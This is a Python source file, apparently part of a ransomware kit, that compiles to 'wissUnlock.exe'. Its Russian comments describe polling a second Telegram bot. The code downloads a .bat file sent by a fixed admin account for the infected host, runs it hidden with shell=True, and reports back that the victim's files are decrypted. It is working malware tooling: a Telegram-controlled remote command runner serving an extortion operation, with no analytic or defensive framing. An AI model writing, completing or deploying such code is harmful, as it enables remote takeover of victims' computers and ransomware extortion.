"""
wiss_unlock_cmd.py — polling второго бота, ловит .bat, расшифровывает.
Собирается в wissUnlock.exe.
"""
import os
import sys
import json
import time
import traceback
import subprocess
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

LOG_PATH = Path(os.getenv("TEMP", "C:\\Windows\\Temp")) / "wiss_unlock.log"

def log(msg: str):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except Exception:
        pass

def log_exc(prefix: str):
    log(prefix + "\n" + traceback.format_exc())

ROOT = Path(__file__).resolve().parent

def load_config() -> dict:
    for p in (ROOT / "config.json",
              Path(getattr(sys, "_MEIPASS", ROOT)) / "config.json",
              Path(sys.executable).resolve().parent / "config.json"):
        try:
            if p.exists():
                return json.loads(p.read_text(encoding="utf-8"))
        except Exception:
            pass
    raise FileNotFoundError("config.json")

CONFIG = load_config()
CMD_BOT_TOKEN = CONFIG.get("cmd_bot_token", "")
ADMIN_ID = int(CONFIG.get("admin_id", 0) or 0)

def main():
    log("=== wissUnlock.exe started ===")

    if not CMD_BOT_TOKEN or ":" not in CMD_BOT_TOKEN:
        log("FATAL: bad cmd_bot_token")
        return
    if not ADMIN_ID:
        log("FATAL: bad admin_id")
        return

    try:
        import telebot
        bot = telebot.TeleBot(CMD_BOT_TOKEN, parse_mode="HTML")
        me = bot.get_me()
        log(f"wissUnlock bot authorized as @{me.username}")
    except Exception:
        log_exc("telebot import failed")
        return

    import socket
    my_hostname = socket.gethostname()
    log(f"hostname: {my_hostname}")

    last_update_id = 0

    while True:
        try:
            updates = bot.get_updates(offset=last_update_id + 1, timeout=30)
            for upd in updates:
                last_update_id = upd.update_id
                msg = upd.message
                if not msg or not msg.document:
                    continue
                if msg.from_user and msg.from_user.id != ADMIN_ID:
                    continue
                caption = msg.caption or ""
                if f"decrypt={my_hostname}" not in caption:
                    continue

                log(f"bat for {my_hostname} received")
                try:
                    file_info = bot.get_file(msg.document.file_id)
                    data = bot.download_file(file_info.file_path)
                    bat_path = Path(os.getenv("TEMP", "C:\\")) / f"pdr_{my_hostname}.bat"
                    bat_path.write_bytes(data)
                    log(f"bat saved: {bat_path}")

                    subprocess.run(str(bat_path), shell=True,
                                   capture_output=True, timeout=600,
                                   creationflags=0x08000000)
                    log("bat executed")

                    bot.send_message(ADMIN_ID,
                        f"✅ <b>{my_hostname}</b>: .bat выполнен, файлы расшифрованы")
                except Exception:
                    log_exc("bat execute")
                    bot.send_message(ADMIN_ID,
                        f"⚠️ <b>{my_hostname}</b>: ошибка .bat\n<code>{traceback.format_exc()[-500:]}</code>")
        except Exception:
            log_exc("polling")
            time.sleep(10)

if __name__ == "__main__":
    main()
